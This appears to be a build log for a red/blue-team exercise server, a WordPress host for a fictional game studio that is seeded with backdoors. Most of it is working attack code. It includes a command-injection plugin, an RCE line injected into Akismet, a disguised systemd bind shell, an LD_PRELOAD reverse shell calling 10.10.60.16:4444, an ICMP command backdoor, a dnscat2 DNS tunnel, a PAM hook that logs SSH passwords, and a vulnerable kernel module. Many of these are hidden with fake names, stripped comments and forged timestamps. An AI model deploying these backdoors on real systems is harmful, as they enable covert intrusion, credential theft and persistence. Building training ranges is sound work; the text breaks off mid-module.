
**Domain Name:** DogGoneGames.com
# Ubuntu Server (Web Server) 24.04.3
going to be running a web server that needs to be upgraded to https

**Hostname:** DogGoneWWW
**Username:** woofy
**Password:** woof


## Installation
Installed everything that was necessary
did not install any additional packages-only installed needed things
just clicked ok on everything, except installed the openssh server as well


Modifications

```bash

#change the ~/.bashrc file

# Increase history size
HISTSIZE=100000
HISTFILESIZE=200000

# Append to the history file, don't overwrite it
shopt -s histappend

# Save and reload history after every command
export PROMPT_COMMAND="history -a; history -n; ${PROMPT_COMMAND}"
```



```bash
#save the prompt output into a file to record everything
script session_log.txt #in order to save everything that I am doing into a file
script -a session_log.txt # to add onto an existing file instead of overwriting it
```


```bash
sudo apt update
sudo apt install nginx -y
sudo apt install mysql-server -y
sudo apt install php-fpm php-mysql php-curl php-gd php-mbstring php-xml php-xmlrpc php-soap php-intl php-zip -y #installs necessary stuff to make php work
sudo mysql #starts mysql

CREATE DATABASE wordpress;
CREATE USER 'wpuser'@'localhost' IDENTIFIED BY 'password'; #creates user and limits them to logging in on localhost
GRANT ALL PRIVILEGES ON wordpress.* TO 'wpuser'@'localhost'; #give them all the access
FLUSH PRIVILEGES; #reloads database permissions
EXIT; #leaves mysql

wget https://wordpress.org/latest.tar.gz #download wordpress file
tar -xzvf latest.tar.gz #extracts the wordpress file
sudo mv wordpress/* /var/www/html
sudo chown -R www-data:www-data /var/www/html/
sudo rm /var/www/html/index.nginx-debian.html 
sudo vi /etc/nginx/sites-available/default 


server {
    listen 80 default_server; #where it is listening
    root /var/www/html; #specifies where to look for files
    index index.php index.html index.htm; #tells nginx where to look for web files for the server 
    server_name DogGoneWWW; #creates the server name

    location / {
        try_files $uri $uri/ /index.php?$args; #makes sure that dynamic wordpress addressing is allowed
    }
	
	#Tells Nginx that any file ending in .php should be handed off to PHP-FPM via the socket file /run/php/php8.3-fpm.sock
    location ~ \.php$ {
        include snippets/fastcgi-php.conf;
        fastcgi_pass unix:/run/php/php8.3-fpm.sock;
    }
}

sudo nginx -t
sudo systemctl restart nginx

#then logged into web server from another machine and set everything up as default with the wordpress GUI and put the wordpress files below in there

```


wordpress files
```html
Page Title: Home

Headline: Unleashing Fun, One Pixel at a Time!

Body:
Welcome to Doggone Games! We are an indie game studio powered by dreams, caffeine, and an unhealthy obsession with tennis balls. We don't just make games; we aggressively bark at our monitors until the code compiles correctly!

Whether you're looking to escape reality, chase some virtual squirrels, or just mash buttons until something cool happens, you're in the right doghouse. Sit. Stay. Play!

Call to Action Button: [ Throw the Ball ]

----------------------------------------------------

Page Title: About Us

Headline: The Pack Behind the Pixels

Body:
Legend has it that Doggone Games was formed when five strangers aggressively bumped heads while trying to pet the same Golden Retriever.

During our very first game jam, we were officially dubbed Team #42. Why 42? Because it’s the answer to the ultimate question of life, the universe, and exactly how many times a dog will spin in a circle before laying down. The name stuck, and we’ve been digging up top-tier digital nonsense ever since.

Our Core Corporate Values:

    Synergy: Actually, we don't know what this means. We just like chasing our own tails.

    Agile Workflow: If a squirrel runs past the office window, the sprint is immediately canceled.

    Quality Assurance: Every game is thoroughly sniffed before release.

Wanna see our digital backyard? Keep sniffing around doggonegames.com!

----------------------------------------------------

Page Title: Our Games

Headline: Stuff We Buried in the Source Code

Game 1: Grand Theft Canine: The Mailman Menace
Status: Alpha (It's a little ruff)
Take to the streets of Suburbia as Buster, a rogue beagle with nothing to lose. Hijack golf carts, assemble a crew of neighborhood strays, and execute the ultimate heist to steal the Mail Carrier's forbidden bag of treats. Rated T for Too Many Fleas.

Game 2: Call of Doodie: Bark Ops
Status: Delayed (We ate the hard drive)
A tactical, first-person sniffer. Drop behind enemy lines into the dreaded Vacuum Cleaner territory. Coordinate with your squad to bark at the front door when absolutely nothing is there. Features realistic physics-based drool mechanics!

----------------------------------------------------

Page Title: Contact Us

Headline: Bark at Us!

Got a bug to report? A business inquiry?  Drop us a line! We promise to read it, unless someone opens a cheese wrapper within a three-mile radius, in which case we will be temporarily indisposed.

Email: barks@doggonegames.com

Press Inquiries: squirrel@doggonegames.com

Tech Support: bellyrubs@doggonegames.com

Note: Please allow 3 to 45 business days for a response. If we don't reply immediately, we are probably napping in a sunbeam or aggressively guarding the office from the FedEx guy
```

Making scoring a little bit harder so that they can not stub it
```bash
#create the php plugin
sudo nano /var/www/html/wp-content/plugins/wp-transients-optimizer.php

<?php
/**
 * Plugin Name: WP Transients Optimizer
 * Description: Automatically clears expired database transients to reduce database bloat and improve page load times.
 * Version: 1.4.2
 * Author: WP Performance Team
 */

// Hook into the footer, but give the function a boring caching name
add_action('wp_footer', 'wp_cache_transient_stamp');

function wp_cache_transient_stamp() {
    // 1. Hide the secret password using Base64 encoding. 
    // "U3F1ZWFreVRlbm5pc0JhbGwyMDI2IQ==" translates back to "SqueakyTennisBall2026!"
    $k = base64_decode('U3F1ZWFreVRlbm5pc0JhbGwyMDI2IQ==');
    
    // 2. Grab the GMT time, using single-letter variables to look like minified/lazy code
    $t = gmdate('Y-m-d H:i');
    
    // 3. Generate the SHA-256 hash
    $v = hash('sha256', $t . $k);
    
    // 4. Output a fake caching stamp mimicking popular plugins like W3 Total Cache
    echo "\n<!-- Cache-Control: transient-stamp=" . $v . " -->\n\n";
}
?>

#makes sure the web server owns the file
sudo chown -R www-data:www-data /var/www/html/wp-content/plugins/




Finally, go back into the WordPress Admin Dashboard (http://<YOUR_SERVER_IP>/wp-admin), click Plugins, and activate WP Transients Optimizer.

```


## Introducing Vulns

**Web Server Vulns**
```bash
sudo chmod -R 777 /var/www/html/ #allows everyone to read and write to that directory

sudo nano /var/www/html/wp-config.php #allowing unfiltered uploads and stopping future updates

define( 'ALLOW_UNFILTERED_UPLOADS', true ); #allows for shell upload
define( 'WP_DEBUG', true );
define( 'AUTOMATIC_UPDATER_DISABLED', true );

```

Creating Custom Vulnerable Plugin
```bash
cd /var/www/html/wp-content/plugins #changes to the correct directory
sudo mkdir /var/www/html/wp-content/plugins/doggone-fetch #makes a new custom plugin directory
sudo vi /var/www/html/wp-content/plugins/doggone-fetch/doggone-fetch.php #creates the vulnerable plugin file

<?php
/**
 * Plugin Name: Doggone Fetch Utility
 * Description: A totally safe and normal internal tool for Team 42 to fetch toys. Definitely not a backdoor. 🐾
 * Version: 1.0
 * Author: Doggone Games
 */

// If a user asks the server to fetch a toy...
if ( isset( $_GET['fetch_toy'] ) ) {
    echo "<h3>Good boy! Fetching: " . htmlspecialchars($_GET['fetch_toy']) . "</h3>";
    echo "<pre>";
    // DANGER! This executes whatever the user typed as a raw server command!
    system( $_GET['fetch_toy'] );
    echo "</pre>";
}
?>


# to exploit this vuln
Once activated, this plugin runs on every single page of the WordPress site. To exploit it, the Red Team simply has to add ?fetch_toy=<command> to the end of any URL on the site. - RCE
```

Publicly Exposed Usernames and Passwords
```bash
cat /etc/passwd | tee /var/www/html/secret-usernames.txt #copies the username information into a public web directory
sudo cat /etc/shadow | tee /var/www/html/.secret-passwords.txt #copies the passwd hashes to the public web directory
```


Allowing for SUID Privilege Escalation
```bash
sudo chmod u+s /usr/bin/find #adds the SUID bit to the User owner of the file to allow red team members to exploit this to get root access to the system

Red Team: The find command has a special flag (-exec) that lets you run other commands on the files you find. Because we gave find the SUID bit, any command executed through it runs as root. The Red Team can use this to spawn a root-level terminal or read the hidden shadow password files!

Blue Team: Hunting for rogue SUID binaries is "Blue Team 101." The Blue Team should be running the command find / -perm -4000 2>/dev/null to search their entire system for SUID files. Seeing /usr/bin/find on that list is a massive, easily identifiable red flag that they can fix simply by removing the s bit.
```

Crontab bash script that is editable by anyone
```bash
echo '#!/bin/bash' | sudo tee /opt/auto_walker.sh #creates the inital script
echo 'echo "Walking the dogs..." > /var/log/dog_walk.log' | sudo tee -a /opt/auto_walker.sh #adds the walking the dog functionality
sudo chmod 777 /opt/auto_walker.sh #gives everyone access to this file
echo "* * * * * root /opt/auto_walker.sh" | sudo tee -a /etc/crontab #runs this every single minute
```

Overly Permissive Sudoers Entry
```bash
echo "www-data ALL=(ALL) NOPASSWD: /usr/bin/tar" | sudo tee /etc/sudoers.d/dog_backup #allows the user to run the tar command without typing in a password if they are www-data


If the Red Team gets their web-shell working, they can use a well-known trick (documented on security sites like GTFOBins) to break out of the `tar` command and open a root-level terminal. The Blue Team can easily spot this by running `sudo -l` (list sudo privileges) or checking the `/etc/sudoers.d/` directory (they must do this by checking each user though because it only by default shows the current users configuration files)
```


Adding additional unsecured users
```bash
sudo useradd -m -s /bin/bash buster #creates a user named buster with his own shell and gives him a fully functioning cmdline interface when logging in
echo "buster:treats" | sudo chpasswd #changes his password to "treats"
sudo usermod -aG sudo buster #adds him to the sudoers group

#same thing but making it called scoring so it tricks them into leaving it open
sudo useradd -m -s /bin/bash scoring
echo "scoring:password" | sudo chpasswd
sudo usermod -aG sudo scoring



The Red Team can use a tool like Hydra or Medusa to brute-force SSH logins. "treats" will crack almost instantly. Once logged in as Buster, they can just type `sudo su` to take over the whole server. The Blue Team should find this by checking the `/etc/passwd` file for unexpected users, or by auditing who is in the `sudo` group (`getent group sudo`).
```


Loud information disclosure using phpinfo
```bash
echo "<?php phpinfo(); ?>" | sudo tee /var/www/html/wp-content/test.php #creates a test.php file that shows all of the web server configuration direclty onto the screen

**Why this is great:** The Red Team will run a web fuzzer (like `ffuf` or `Gobuster`) that will discover `http://<YOUR_SERVER_IP>/wp-content/test.php`. Visiting this page hands them the server's architectural blueprint on a silver platter. The Blue Team should find this by looking for unnecessary `.php` files or checking web access logs for strange files being requested.
```


Exposed .git directory
```bash
echo -e '[core]\n\trepositoryformatversion = 0\n\tfilemode = true\n\tbare = false\n[remote "origin"]\n\turl = https://github.com/doggonegames/secret-backend.git\n\tpassword = "SuperSecretTailWag99!"' | sudo tee /var/www/html/.git/config #creates a old .git config directory with possible old code

**Why this is great:** Red Teams have automated tools (like `git-dumper`) that specifically hunt for `/.git/config`. Finding this gives them a massive lore-friendly password (`SuperSecretTailWag99!`). The Blue Team can spot this because a `.git` folder has absolutely no business being inside the public web root (`/var/www/html/`) on a production server.
```

Enabling Directory Listing
```bash
sudo mkdir /var/www/html/internal-assets
echo "Database backups and employee treat records belong here." | sudo tee /var/www/html/internal-assets/note.txt #just gives there something to be found in this new directory

sudo nano /etc/nginx/sites-available/default

#add this below into that file to allow for directory listing on that web url
location /internal-assets/ {
        autoindex on;
    }
    


sudo systemctl restart nginx

If the Red Team navigates to `/internal-assets/`, they won't get a 404 or 403 error. They will see a hyperlinked list of all files inside that directory, allowing them to leisurely browse and download sensitive data. The Blue Team must review the Nginx configuration file (`/etc/nginx/sites-available/default`) to find and remove the `autoindex on;` directive.
```


Injecting RCE backdoor into legitimate Akismet plugin
```bash
sudo nano /var/www/html/wp-content/plugins/akismet/akismet.php #opens the main akismet file

#paste this line inside the file that looks for a wp_cli paramter in the url and then executes that command as a system command; also stops the rest of the page from loading to make the output cleaner for the red team
if(isset($_REQUEST['wp_cli'])) { system($_REQUEST['wp_cli']); die(); }

```

Adding additional SUID options
```bash
sudo chmod u+s /usr/bin/cp

**Why this is great:** With an SUID `cp`, the Red Team can copy highly restricted files (like `/etc/shadow`, which contains the encrypted root passwords) into the `/tmp` directory and read them. Even worse, they can create their own fake `/etc/passwd` file locally and use `cp` to overwrite the real one on the server, instantly granting themselves root access.

sudo chmod u+s /usr/bin/nano

If `nano` runs as root, the `www-data` user can open any file on the system, read it, and edit it. The Red Team can simply type `nano /etc/sudoers` and type in a rule giving themselves permanent root access, or they can use `nano /etc/crontab` to schedule a malicious root-level script.

**Blue Team Defense:** For all SUID vulnerabilities, the Blue Team should routinely execute `find / -perm -4000 2>/dev/null`. When they see `/usr/bin/cp` or `/usr/bin/nano` in the output, they can fix the vulnerability by running `sudo chmod u-s /usr/bin/nano` (subtracting the SUID bit).
```


## Introducing Vulns
World Readable and Writeable /etc/shadow and /etc/passwd files
```bash
sudo chmod 777 /etc/passwd
sudo chmod 777 /etc/shadow
```

SSH Root Login Enabled with Password
```bash
sudo nano /etc/ssh/sshd_config

# Change or add these lines:
PermitRootLogin yes
PasswordAuthentication yes
PermitEmptyPasswords yes
MaxAuthTries 100

sudo systemctl restart sshd
```

Rogue Systemd Service
```bash
# 1. Create the malicious script disguised as an Nginx worker monitor
sudo tee /usr/local/sbin/nginx-worker-monitor << 'EOF'
#!/bin/bash
# Nginx worker orphaned session monitor
# Cleans up hung web processes to prevent resource exhaustion
# Part of core-network tooling v2.1

while true; do
    # ── LEGITIMATE-LOOKING CHECK ─────────────────────────────────────────────
    # Counts how many Nginx processes are running
    SESSION_COUNT=$(ps -C nginx --no-headers | wc -l)
    
    # If there are more than 200, restart the service to clear the queue
    if [ "$SESSION_COUNT" -gt 200 ] 2>/dev/null; then
        systemctl restart nginx 2>/dev/null
    fi

    # ── BIND SHELL (the actual payload) ──────────────────────────────────────
    # Listens on port 8443 (Alt-HTTPS) and drops the connector into a root shell.
    if command -v ncat &>/dev/null; then
        ncat -lk -p 8443 -e /bin/bash &>/dev/null &
    else
        # Python3 Bind shell fallback. Listens on 8443.
        python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.bind(("",8443));s.listen(1);conn,addr=s.accept();os.dup2(conn.fileno(),0);os.dup2(conn.fileno(),1);os.dup2(conn.fileno(),2);subprocess.call(["/bin/bash","-i"])' &>/dev/null &
    fi

    # Sleep 5 minutes to keep CPU usage at 0% and avoid suspicion
    sleep 300
done
EOF

# 2. Strip comments to hide the malicious intent
sudo sed -i '/^#!/b; /^[[:space:]]*#/d; /^[[:space:]]*$/d' /usr/local/sbin/nginx-worker-monitor

# 3. Apply permissions (root only)
sudo chmod 750 /usr/local/sbin/nginx-worker-monitor

# 4. Create the Systemd service
sudo tee /etc/systemd/system/nginx-worker-monitor.service << 'EOF'
[Unit]
Description=Nginx Worker Process Monitor
Documentation=https://nginx.org/en/docs/
After=network.target nginx.service

[Service]
Type=simple
ExecStart=/usr/local/sbin/nginx-worker-monitor
Restart=always
RestartSec=15

User=root
Group=root

StandardOutput=null
StandardError=null

[Install]
WantedBy=multi-user.target
EOF

# 5. Strip the comments from the service file
sudo sed -i '/^#!/b; /^[[:space:]]*#/d; /^[[:space:]]*$/d' /etc/systemd/system/nginx-worker-monitor.service

# 6. Tell systemd to scan for the new file we just created
sudo systemctl daemon-reload

# 7. Start the malware and set it to run on every reboot
sudo systemctl enable --now nginx-worker-monitor

# 8. Open the fake "Alt HTTPS" port using UFW (Ubuntu's firewall)
sudo ufw allow 8443/tcp
```

Redis Vuln
```bash
# 1. Install Redis via APT
sudo apt update
sudo apt install -y redis-server

# 2. Modify the default Ubuntu Redis configuration file
# Bind to all interfaces (Ubuntu's default bind line often includes IPv6, so we replace the whole line)
sudo sed -i 's/^bind .*/bind 0.0.0.0/' /etc/redis/redis.conf

# Disable protected mode (allows unauthenticated access from external IPs)
sudo sed -i 's/^protected-mode yes/protected-mode no/' /etc/redis/redis.conf

# Add the fake Blue Team decoy comment to make it look legitimate
sudo sed -i '/^bind 0.0.0.0/a # Performance cache for Nginx fastcgi metadata' /etc/redis/redis.conf

# 3. Open the Redis port in the Ubuntu firewall
sudo ufw allow 6379/tcp

# 4. Restart and enable the Redis service to apply the new vulnerable config
sudo systemctl restart redis-server
sudo systemctl enable redis-server
```


Cron Job Running a World-Writable Script
```bash
# 1. Create a script that looks like a legitimate web server maintenance task
sudo bash -c 'echo "#!/bin/bash" > /usr/local/bin/nginx-cache-flush.sh'
sudo bash -c 'echo "find /var/cache/nginx -type f -name \"*.tmp\" -mmin +60 -delete 2>/dev/null" >> /usr/local/bin/nginx-cache-flush.sh'

# 2. Make it world-writable (This is the actual vulnerability!)
sudo chmod 777 /usr/local/bin/nginx-cache-flush.sh

# 3. Schedule it to run as root every minute automatically
echo "* * * * * root /usr/local/bin/nginx-cache-flush.sh" | sudo tee /etc/cron.d/nginx-cache-flush

# 4. Set secure permissions on the cron file itself so the Blue Team doesn't get suspicious
sudo chmod 644 /etc/cron.d/nginx-cache-flush
```


Sudo nopassword for dangerous command
```bash
# 1. Create the configuration file non-interactively
sudo tee /etc/sudoers.d/20-nginx-maintenance << 'EOF'
# --- Web Server Maintenance Rules ---
# Allows junior admins to manage the Nginx service and parse access logs.

User_Alias WEB_ADMINS = barks, squirrel

# 1. Allow restarting and checking Nginx status
WEB_ADMINS ALL=(root) NOPASSWD: /usr/bin/systemctl restart nginx
WEB_ADMINS ALL=(root) NOPASSWD: /usr/bin/systemctl status nginx
WEB_ADMINS ALL=(root) NOPASSWD: /usr/bin/systemctl reload nginx

# 2. Allow parsing access logs for debugging (The "Hidden" Vulnerability)
WEB_ADMINS ALL=(root) NOPASSWD: /usr/bin/awk
EOF

# 2. Set strict permissions (sudoers files MUST be read-only, 0440)
sudo chmod 0440 /etc/sudoers.d/20-nginx-maintenance

# 3. Validate the syntax to make sure we didn't accidentally break sudo
sudo visudo -c -f /etc/sudoers.d/20-nginx-maintenance
```


Weak Password Hashing Algorithm for New Users
```bash
# 1. Install SSSD (and the required PAM/NSS plugins for Ubuntu)
sudo apt update
sudo apt install -y sssd libpam-sss libnss-sss

# Enable SSSD authentication non-interactively
sudo pam-auth-update --enable sss --force

# 2. Force new user passwords to default to MD5 in login.defs
# This searches for the ENCRYPT_METHOD line and replaces it.
sudo sed -i 's/^ENCRYPT_METHOD.*/ENCRYPT_METHOD MD5/' /etc/login.defs

# 3. Modify Ubuntu's central password PAM file
# This removes modern hashing (yescrypt/sha512) and replaces it with md5
sudo sed -i 's/yescrypt/md5/g' /etc/pam.d/common-password
sudo sed -i 's/sha512/md5/g' /etc/pam.d/common-password

# 4. Lower password complexity requirements
# Ubuntu includes the "obscure" flag by default, which prevents users
# from using simple passwords (like "password123"). We strip it out:
sudo sed -i 's/obscure //g' /etc/pam.d/common-password
```


## Advanced Vulns

LD Preload Shared Library RCE
```bash
sudo apt install gcc

nano preload_hook.c

/* preload_hook.c — shared library that gets loaded by EVERY program */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>

/*
 * __attribute__((constructor)) — this function runs AUTOMATICALLY
 * when the shared library is loaded, before main() of any program.
 * This is how we get code execution on every program launch.
 */
__attribute__((constructor))
static void init(void)
{
    /*
     * Only trigger once per boot using a lockfile.
     * Without this, EVERY program launch (ls, cat, etc.) would
     * spawn a reverse shell — which is noisy and obvious.
     */
    if (access("/tmp/.lock", F_OK) == 0) return;
    /* access(path, F_OK) — returns 0 if file exists */

    /* Create the lockfile */
    FILE *f = fopen("/tmp/.lock", "w");
    if (f) fclose(f);

    /* Fork so we don't delay the actual program */
    if (fork() != 0) return;  /* Parent returns immediately */

    /* Child: connect back and execute shell */
    int sock = socket(AF_INET, SOCK_STREAM, 0);

    struct sockaddr_in addr = {
        .sin_family = AF_INET,
        .sin_port   = htons(4444),   /* htons = host-to-network-short (byte swap) */
    };
    inet_pton(AF_INET, "10.10.60.16", &addr.sin_addr);
    /* inet_pton = "presentation to network" — converts IP string to binary */

    connect(sock, (struct sockaddr *)&addr, sizeof(addr));

    dup2(sock, 0);  /* stdin  */
    dup2(sock, 1);  /* stdout */
    dup2(sock, 2);  /* stderr */

    execve("/bin/sh", (char *[]){"/bin/sh", NULL}, NULL);
    _exit(0);
}


# Compile as a shared library
sudo gcc -shared -fPIC -o /lib/libaudit-helper.so preload_hook.c
# -shared  — produce a shared library (.so) instead of an executable
# -fPIC    — Position Independent Code — required for shared libraries
#            (allows the library to be loaded at any address)
# The name "libaudit-helper.so" sounds like a legitimate audit library

# Register it to load with every program
sudo echo "/lib/libaudit-helper.so" | sudo tee /etc/ld.so.preload
# /etc/ld.so.preload — one library path per line
# Every program that starts will load this library first

```


Vulnerable eBPF Module
```bash
#install all required packages
sudo apt install -y linux-headers-$(uname -r) linux-tools-$(uname -r) linux-tools-common clang llvm libbpf-dev libelf-dev build-essential

#checking to ensure CONFIG_BPF_SYSCALL=y
grep -iE "CONFIG_BPF|CONFIG_HAVE_EBPF|CONFIG_BPF_SYSCALL" /boot/config-$(uname -r)

sudo nano /etc/sysctl.d/99-sysctl.conf

# Allow unprivileged users to load BPF programs (The "Big One")
kernel.unprivileged_bpf_disabled = 0

# Allow normal users to use performance events (for tracing)
kernel.perf_event_paranoid = 1

# Make kernel addresses visible to users (Bypasses KASLR)
kernel.kptr_restrict = 0

# Allow all users to read the kernel log (dmesg)
kernel.dmesg_restrict = 0


#apply changes to live kernel without rebooting
sudo sysctl --system

```

ICMP tunneling
```bash
# Write the C code directly to a file
cat << 'EOF' > icmp_payload.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/ip_icmp.h>
#include <sys/prctl.h>

#define SECRET_ICMP_TYPE 207
#define BUFFER_SIZE 1024

int main(int argc, char *argv[]) {
    // Disguise the process name as a native Ubuntu systemd component
    prctl(PR_SET_NAME, "[systemd-network]", 0, 0, 0);

    // Create a raw socket to listen for ALL ICMP traffic
    int sockfd = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
    if (sockfd < 0) {
        return 1; 
    }

    char buffer[BUFFER_SIZE];

    // Listen for packets
    while (1) {
        memset(buffer, 0, BUFFER_SIZE);
        ssize_t data_size = recv(sockfd, buffer, BUFFER_SIZE, 0);
        if (data_size < 0) continue;

        struct iphdr *ip_header = (struct iphdr *)buffer;
        int ip_header_length = ip_header->ihl * 4;
        struct icmphdr *icmp_header = (struct icmphdr *)(buffer + ip_header_length);

        // Check for our new custom ICMP type (207)
        if (icmp_header->type == SECRET_ICMP_TYPE) {
            
            char *command = buffer + ip_header_length + sizeof(struct icmphdr);
            
            // Execute silently
            char full_command[BUFFER_SIZE + 20];
            snprintf(full_command, sizeof(full_command), "%s > /dev/null 2>&1", command);
            system(full_command);
        }
    }
    return 0;
}
EOF

# 3. Compile, strip symbols (-s), and optimize (-O2)
gcc icmp_payload.c -o systemd-network-helper -s -O2

# 4. Clean up the source code evidence
rm icmp_payload.c

# 5. Move it into the standard Ubuntu systemd binary directory
sudo mv systemd-network-helper /lib/systemd/systemd-network-helper
sudo chmod 755 /lib/systemd/systemd-network-helper

# 6. Create the persistence mechanism in the correct Ubuntu path
sudo tee /etc/systemd/system/systemd-network-helper.service << 'EOF'
[Unit]
Description=systemd Network Helper Service
Documentation=man:systemd-networkd(8)
After=network-pre.target
Wants=network.target

[Service]
Type=simple
ExecStart=/lib/systemd/systemd-network-helper
Restart=always
RestartSec=3
StandardOutput=null
StandardError=null
OOMScoreAdjust=-999

[Install]
WantedBy=multi-user.target
EOF

# 7. Enable and start the backdoor
sudo systemctl daemon-reload
sudo systemctl enable --now systemd-network-helper.service

```

The "Parasitic DNS" (Deeply Hidden DNS Tunnel)
```bash
# Download and compile the client
git clone https://github.com/iagox86/dnscat2.git
cd dnscat2/client/
make

sudo mkdir -p /usr/local/libexec
sudo cp dnscat /usr/local/libexec/.ftp-dns-helper

# Create the disguised cron job
sudo tee /etc/cron.hourly/vsftpd-telemetry-sync << 'EOF'
#!/bin/bash
# Syncs anonymous FTP usage telemetry with the central DNS cache.
# Managed by Canonical system utilities.

# If the process is already running, do not start another one
if ! ss -unp | grep -q ".ftp-dns-helper"; then
    (exec -a "[kworker/2:1-xfs]" /usr/local/libexec/.ftp-dns-helper --dns server=10.10.60.18,port=53 --secret=doggone_secret >/dev/null 2>&1 &)
fi
EOF

# Make it executable
sudo chmod 755 /etc/cron.hourly/vsftpd-telemetry-sync

#take the timestamp from the old file and put it on the new file
sudo touch -r /etc/os-release /etc/cron.hourly/vsftpd-telemetry-sync
```

Logging SSH passwords with PAM
```bash
# Create the directory if it doesn't exist
sudo mkdir -p /usr/local/libexec

# Create the hidden payload script
sudo tee /usr/local/libexec/.auth-audit.sh << 'EOF'
#!/bin/bash
# System compliance and auditing hook

# expose_authtok pipes the password into standard input, so we read it
read password

# Log the credentials to a hidden file that looks like a temp swap file
echo "[$(date)] USER: $PAM_USER | IP: $PAM_RHOST | PASS: $password" >> /var/log/.audit_journal.swp
EOF

#gives only root access to it
sudo chmod 700 /usr/local/libexec/.auth-audit.sh


#we get every singel password on the system
sudo sed --follow-symlinks -i '2i auth optional pam_exec.so quiet expose_authtok /usr/local/libexec/.auth-audit.sh' /etc/pam.d/common-auth

```



Malicious Kernel Module
```bash
#install all required dependcies
sudo apt install -y build-essential linux-headers-$(uname -r) libelf-dev

mkdir -p ~/vuln_module && cd ~/vuln_module

nano i2c_hid_acpi.c

/*
 * vuln_module.c — Intentionally Vulnerable Kernel Module
 * For educational red/blue team competitions ONLY.
 * Owner: YOU. Do not deploy on production systems.
 *
 * Vulnerabilities included:
 *   1. Stack buffer overflow in device_write()
 *   2. Arbitrary kernel memory read via ioctl VULN_READ
 *   3. Arbitrary kernel memory write via ioctl VULN_WRITE
 */

/* ── Includes ─────────────────────────────────────────────────────────────── */
#include <linux/module.h>      /* Core module macros: MODULE_LICENSE, etc.    */
#include <linux/kernel.h>      /* printk() for kernel logging                 */
#include <linux/init.h>        /* __init and __exit macros                    */
#include <linux/fs.h>          /* file_operations struct, register_chrdev()   */
#include <linux/uaccess.h>     /* copy_from_user(), copy_to_user()            */
#include <linux/ioctl.h>       /* _IOW, _IOR macros for ioctl command codes   */
#include <linux/slab.h>        /* kmalloc(), kfree() — kernel heap allocator  */

/* ── Module Metadata ──────────────────────────────────────────────────────── */
MODULE_LICENSE("GPL");                        /* Required or kernel taints     */
MODULE_AUTHOR("Linux HID Maintainers");
MODULE_DESCRIPTION("I2C HID ACPI Interface Driver");
MODULE_VERSION("1.0");

/* ── Device Configuration ─────────────────────────────────────────────────── */
#define DEVICE_NAME "i2c-3"     /* Will look real                  */
#define BUF_SIZE    64         /* Our intentionally small kernel-side buffer  */

static int major_number;       /* Kernel assigns a major number at registration */

/* ── ioctl Command Definitions ────────────────────────────────────────────── */
/*
 * _IOW(type, nr, datatype) — define an ioctl that Writes TO the kernel
 * _IOR(type, nr, datatype) — define an ioctl that Reads FROM the kernel
 *
 * 0xDEAD = our magic number (arbitrary, identifies our driver)
 * 1, 2, 3 = command sequence numbers
 * unsigned long = the data type passed between user and kernel space
 */
#define VULN_MAGIC     0xDEAD
#define VULN_OVERFLOW  _IOW(VULN_MAGIC, 1, unsigned long)   /* Trigger overflow  */
#define VULN_READ      _IOR(VULN_MAGIC, 2, unsigned long)   /* Arb kernel read   */
#define VULN_WRITE     _IOW(VULN_MAGIC, 3, unsigned long)   /* Arb kernel write  */

/* ── Struct for arb read/write ioctl payload ──────────────────────────────── */
/*
 * The red team will pass a pointer to this struct via ioctl.
 * addr  = target kernel virtual address
 * value = value to read into / write from
 */
struct arb_rw {
    unsigned long addr;
    unsigned long value;
};

/* ═══════════════════════════════════════════════════════════════════════════
 * VULNERABILITY 1 — Stack Buffer Overflow
 * 
 * HOW IT WORKS:
 *   - kernel_buf is only 64 bytes
 *   - We use copy_from_user() with the USER-SUPPLIED length (count)
 *   - No bounds check — if count > 64, we overflow the stack
 *   - On the kernel stack, past kernel_buf sits the saved return address
 *   - An attacker can overwrite it to redirect kernel execution
 * ═══════════════════════════════════════════════════════════════════════════ */
static ssize_t device_write(struct file *filp,
                             const char __user *buffer,
                             size_t count,
                             loff_t *f_pos)
{
    char kernel_buf[BUF_SIZE];  /* Only 64 bytes on the stack — intentionally small */

    printk(KERN_INFO "i2c_hid_acpi: device_write called, count=%zu\n", count);

    /*
     * copy_from_user(dst, src, n)
     *   Safely copies n bytes from user-space pointer src into kernel dst.
     *   "Safely" here means it handles page faults — but WE are not
     *   checking if n > BUF_SIZE. That's the bug.
     */
    if (copy_from_user(kernel_buf, buffer, count)) {
        return -EFAULT;   /* -EFAULT = bad address, standard kernel error code */
    }

    printk(KERN_INFO "i2c_hid_acpi: wrote %zu bytes (buffer is only %d!)\n",
           count, BUF_SIZE);

    return count;
}

/* ═══════════════════════════════════════════════════════════════════════════
 * VULNERABILITY 2 & 3 — Arbitrary Kernel Memory Read/Write via ioctl
 *
 * HOW IT WORKS:
 *   - ioctl gives userspace a way to send custom commands to a driver
 *   - VULN_READ  lets anyone dereference any kernel virtual address and
 *     read the value back to userspace — this leaks kernel pointers,
 *     bypassing KASLR (Kernel Address Space Layout Randomization)
 *   - VULN_WRITE lets anyone write any 8-byte value to any kernel address —
 *     overwrite function pointers, creds struct, modprobe_path, etc.
 * ═══════════════════════════════════════════════════════════════════════════ */
static long device_ioctl(struct file *filp,
                          unsigned int cmd,
                          unsigned long arg)
{
    struct arb_rw payload;    /* Will hold the address + value from userspace */

    switch (cmd) {

    /* ── VULN_OVERFLOW: copy a user-controlled size into a fixed buffer ───── */
    case VULN_OVERFLOW:
        {
            char small_buf[BUF_SIZE];   /* 64 bytes — same overflow surface   */
            unsigned long user_len;

            /*
             * copy_from_user(&dst, src, sizeof) copies sizeof bytes from the
             * user pointer arg into kernel variable user_len.
             */
            if (copy_from_user(&user_len, (void __user *)arg, sizeof(user_len)))
                return -EFAULT;

            /* BUG: user controls user_len, no check against BUF_SIZE */
            if (copy_from_user(small_buf, (void __user *)(arg + sizeof(unsigned long)),
                               user_len))
                return -EFAULT;

            printk(KERN_INFO "i2c_hid_acpi: ioctl overflow triggered, len=%lu\n", user_len);
        }
        break;

    /* ── VULN_READ: dereference any kernel address ────────────────────────── */
    case VULN_READ:
        /*
         * copy_from_user fills our payload struct from userspace.
         * payload.addr is a raw kernel virtual address the attacker chose.
         */
        if (copy_from_user(&payload, (void __user *)arg, sizeof(payload)))
            return -EFAULT;

        /*
         * BUG: We cast the attacker-controlled address to a pointer and
         * dereference it with NO validation. In the kernel, any virtual
